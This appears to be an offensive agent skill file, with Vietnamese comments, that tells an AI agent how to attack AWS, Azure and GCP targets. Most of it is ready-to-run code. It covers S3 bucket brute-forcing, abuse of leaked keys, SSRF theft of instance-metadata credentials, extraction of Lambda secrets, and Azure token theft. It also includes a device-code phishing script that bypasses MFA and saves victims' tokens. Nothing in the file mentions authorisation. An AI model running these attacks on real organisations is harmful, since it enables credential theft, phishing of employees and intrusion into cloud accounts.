---
name: cloud-attack
description: "Invoke this skill when target uses AWS, Azure, or GCP. Enumerates misconfigurations: public S3 buckets, over-privileged IAM roles, EC2 metadata SSRF, Lambda abuse, Azure AD token theft, service account key exposure. Uses pacu (AWS) and scoutsuite (multi-cloud)."
---

# cloud-attack: AWS / Azure / GCP pentesting

## Chọn theo cloud provider

```
Thấy *.s3.amazonaws.com / .aws/ keys  → Section A (AWS)
Thấy .azure.com / .onmicrosoft.com    → Section B (Azure AD)
Thấy .googleapis.com / service account JSON → Section C (GCP)
Chưa biết dùng cloud gì               → Section D (fingerprint)
```

---

## A. AWS

### A1. Enum S3 buckets public (không cần key)

```bash
TARGET="TARGET_DOMAIN"  # targetcorp.com

# Brute-force common bucket names
python3 - << 'EOF'
import requests, concurrent.futures

DOMAIN = "TARGET_DOMAIN"
company = DOMAIN.split(".")[0]  # targetcorp

names = [
    company, f"{company}-backup", f"{company}-dev", f"{company}-prod",
    f"{company}-staging", f"{company}-assets", f"{company}-media",
    f"{company}-data", f"{company}-logs", f"{company}-config",
    f"{company}-uploads", f"{company}-static", f"dev-{company}",
    f"prod-{company}", f"backup-{company}", f"{company}2024",
]

def check_bucket(name):
    urls = [
        f"https://{name}.s3.amazonaws.com/",
        f"https://s3.amazonaws.com/{name}/",
    ]
    for url in urls:
        try:
            r = requests.get(url, timeout=5)
            if r.status_code == 200:
                return name, "PUBLIC", url, r.text[:200]
            elif r.status_code == 403:
                return name, "EXISTS_PRIVATE", url, ""
            elif r.status_code == 404:
                continue
        except: pass
    return name, "NOT_FOUND", "", ""

with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
    for name, status, url, content in ex.map(check_bucket, names):
        if status != "NOT_FOUND":
            print(f"[{status}] {name}")
            if status == "PUBLIC":
                print(f"  URL: {url}")
                print(f"  Content preview: {content[:150]}")
EOF
```

### A2. Enumerate IAM với leaked/found AWS keys

```bash
AWS_KEY="AKIAIOSFODNN7EXAMPLE"
AWS_SECRET="wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"

export AWS_ACCESS_KEY_ID=$AWS_KEY
export AWS_SECRET_ACCESS_KEY=$AWS_SECRET
export AWS_DEFAULT_REGION=us-east-1

# Identify key owner
aws sts get-caller-identity 2>/dev/null

# Enum permissions (non-destructive)
aws iam get-user 2>/dev/null
aws iam list-attached-user-policies --user-name $(aws iam get-user --query 'User.UserName' --output text 2>/dev/null) 2>/dev/null
aws iam list-groups-for-user --user-name $(aws iam get-user --query 'User.UserName' --output text 2>/dev/null) 2>/dev/null

# S3 access
aws s3 ls 2>/dev/null
aws s3 ls s3://TARGET-BUCKET/ 2>/dev/null

# EC2 instances
aws ec2 describe-instances --query 'Reservations[].Instances[].[InstanceId,PublicIpAddress,PrivateIpAddress,State.Name]' --output table 2>/dev/null

# Secrets Manager / Parameter Store (goldmine)
aws secretsmanager list-secrets 2>/dev/null
aws ssm describe-parameters 2>/dev/null
```

### A3. PACU — automated AWS pentesting

```bash
# Pacu là framework audit AWS như Metasploit cho cloud
python3 /opt/pacu/cli.py << 'EOF'
import_keys --key-id AWS_KEY --secret-key AWS_SECRET
run iam__enum_users_roles_policies_groups
run iam__bruteforce_permissions
run s3__bucket_finder
run ec2__enum
run secretsmanager__enum
run lambda__enum
run ecs__enum_task_def
exit
EOF
```

### A4. EC2 Metadata SSRF → IAM role credentials

```bash
# Nếu tìm được SSRF trên app web của target (thường là ở URL fetch, image download)
# Target metadata endpoint: http://169.254.169.254/

# Step 1: Check SSRF via metadata
SSRF_PARAM="url"  # parameter dễ bị SSRF
TARGET_URL="https://app.TARGET_DOMAIN.com/fetch"

curl -s "$TARGET_URL?$SSRF_PARAM=http://169.254.169.254/latest/meta-data/" 2>/dev/null

# Step 2: Get IAM role name
curl -s "$TARGET_URL?$SSRF_PARAM=http://169.254.169.254/latest/meta-data/iam/security-credentials/" 2>/dev/null

# Step 3: Get temporary credentials (nếu có IAM role)
ROLE_NAME="EC2_ROLE_NAME"
curl -s "$TARGET_URL?$SSRF_PARAM=http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE_NAME" 2>/dev/null
# → Trả về: AccessKeyId, SecretAccessKey, Token (temporary creds)

# Step 4: Dùng temp creds (export + set session token)
export AWS_SESSION_TOKEN="TOKEN_FROM_METADATA"
aws sts get-caller-identity
```

### A5. Lambda / ECS / EKS abuse

```bash
# List Lambda functions
aws lambda list-functions --query 'Functions[].[FunctionName,Runtime,Role]' --output table

# Get env vars từ Lambda (thường chứa DB creds, API keys)
for func in $(aws lambda list-functions --query 'Functions[].FunctionName' --output text); do
    echo "=== $func ==="
    aws lambda get-function-configuration --function-name $func \
      --query 'Environment.Variables' 2>/dev/null
done

# Invoke Lambda với payload (nếu có quyền)
aws lambda invoke --function-name TARGET_FUNC \
  --payload '{"cmd":"id"}' /tmp/lambda-out.json 2>/dev/null
cat /tmp/lambda-out.json
```

---

## B. Azure AD

### B1. Enumerate với stolen token

```bash
# Nếu cred-spray trả về valid creds (hoặc EvilGinx steal session token)
TENANT="TARGET_DOMAIN.onmicrosoft.com"
USER="user@TARGET_DOMAIN.com"
PASS="Password123!"

# Lấy token
python3 - << 'EOF'
import msal, json

TENANT = "TARGET_DOMAIN.COM"
USER = "user@TARGET_DOMAIN.com"
PASS = "Password123!"

app = msal.PublicClientApplication(
    "d3590ed6-52b3-4102-aeff-aad2292ab01c",  # Office client
    authority=f"https://login.microsoftonline.com/{TENANT}"
)

result = app.acquire_token_by_username_password(
    USER, PASS,
    scopes=["https://graph.microsoft.com/.default"]
)

if "access_token" in result:
    token = result["access_token"]
    print(f"[+] Token: {token[:50]}...")
    
    import requests
    headers = {"Authorization": f"Bearer {token}"}
    
    # Enum users
    r = requests.get("https://graph.microsoft.com/v1.0/users?$top=50", headers=headers)
    users = r.json().get("value", [])
    print(f"[*] Users ({len(users)}):")
    for u in users[:10]:
        print(f"  {u.get('userPrincipalName')} | {u.get('jobTitle','?')} | {u.get('department','?')}")
    
    # Enum groups (find admin groups)
    r = requests.get("https://graph.microsoft.com/v1.0/groups?$filter=startswith(displayName,'admin')&$top=20", headers=headers)
    for g in r.json().get("value", []):
        print(f"[GROUP] {g['displayName']} (id: {g['id']})")
    
    # List SharePoint sites (may contain sensitive docs)
    r = requests.get("https://graph.microsoft.com/v1.0/sites?search=*&$top=10", headers=headers)
    for s in r.json().get("value", []):
        print(f"[SITE] {s.get('displayName')} → {s.get('webUrl')}")
else:
    print(f"[-] Auth failed: {result.get('error_description','')[:100]}")
EOF
```

### B2. Azure SSRF → managed identity credentials

```bash
# Nếu app chạy trên Azure VM/App Service/Container → có managed identity
# IMDS endpoint: http://169.254.169.254/metadata/identity/oauth2/token

SSRF_URL="https://app.TARGET_DOMAIN.com/fetch?url="

# Get managed identity token for Microsoft Graph
curl -s "${SSRF_URL}http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01%26resource=https://graph.microsoft.com/" \
  -H "Metadata: true" 2>/dev/null

# Get token for Azure Management API (enumerate subscriptions, resources)
curl -s "${SSRF_URL}http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01%26resource=https://management.azure.com/" \
  -H "Metadata: true" 2>/dev/null
```

### B3. Device code phishing → bypass MFA

```python
#!/usr/bin/env python3
"""device-code-phish.py — steal Azure AD token via device code flow (bypasses MFA)"""
import msal, requests, time

TENANT = "TARGET_DOMAIN.COM"
CLIENT_ID = "d3590ed6-52b3-4102-aeff-aad2292ab01c"
SCOPES = ["https://graph.microsoft.com/.default", "offline_access"]

app = msal.PublicClientApplication(
    CLIENT_ID,
    authority=f"https://login.microsoftonline.com/{TENANT}"
)

# Step 1: Get device code
flow = app.initiate_device_flow(scopes=SCOPES)
print(f"\n[*] Send this to victim (via email/chat):")
print(f"{'='*50}")
print(f"Please authenticate your account to access the company portal:")
print(f"1. Go to: {flow['verification_uri']}")
print(f"2. Enter code: {flow['user_code']}")
print(f"{'='*50}\n")
print(f"[*] Waiting for victim to authenticate...")

# Step 2: Poll for completion (up to 15 min)
result = app.acquire_token_by_device_flow(flow)

if "access_token" in result:
    print(f"\n[!!!] VICTIM AUTHENTICATED!")
    print(f"Token: {result['access_token'][:80]}...")
    print(f"Refresh token: {result.get('refresh_token','N/A')[:50]}...")
    
    # Save tokens
    with open("/workspace/creds/azure-tokens.json", "w") as f:
        import json; json.dump(result, f, indent=2)
    
    # Immediate: check who authenticated
    headers = {"Authorization": f"Bearer {result['access_token']}"}
    me = requests.get("https://graph.microsoft.com/v1.0/me", headers=headers).json()
    print(f"[+] Victim: {me.get('userPrincipalName')} | {me.get('displayName')}")
```

---

## C. GCP

```bash
# Nếu tìm được service account key JSON
KEY_FILE="/workspace/creds/service-account.json"

gcloud auth activate-service-account --key-file=$KEY_FILE 2>/dev/null

# Enum projects
gcloud projects list 2>/dev/null

# Storage buckets (public?)
gsutil ls 2>/dev/null
gsutil ls -la gs://TARGET-BUCKET/ 2>/dev/null

# VM instances
gcloud compute instances list 2>/dev/null

# Secrets
gcloud secrets list 2>/dev/null
gcloud secrets versions access latest --secret="TARGET_SECRET" 2>/dev/null

# GCE metadata SSRF
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google" 2>/dev/null
```

---

## D. Cloud fingerprint (chưa biết dùng cloud gì)

```bash
TARGET="TARGET_DOMAIN.COM"

# DNS records → tìm cloud provider
dig TXT $TARGET 2>/dev/null | grep -Ei "v=spf|ms=|google|amazon|azure"
dig CNAME www.$TARGET 2>/dev/null

# Common cloud asset discovery
subfinder -d $TARGET -silent 2>/dev/null | \
  grep -Ei "s3\.|blob\.core\.windows\|storage\.googleapis\|cloudfront\|azurewebsites\|amazonaws"

# Shodan dork
echo "[*] Shodan: search 'org:\"TARGET_DOMAIN\" cloud'"
echo "[*] Or use: nuclei -u https://$TARGET -t /root/nuclei-templates/cloud/"

# Check metadata endpoints directly (if have SSRF already)
for endpoint in \
  "http://169.254.169.254/latest/meta-data/" \
  "http://169.254.169.254/metadata/instance?api-version=2021-02-01" \
  "http://metadata.google.internal/computeMetadata/v1/"; do
  echo "Testing: $endpoint"
done
```
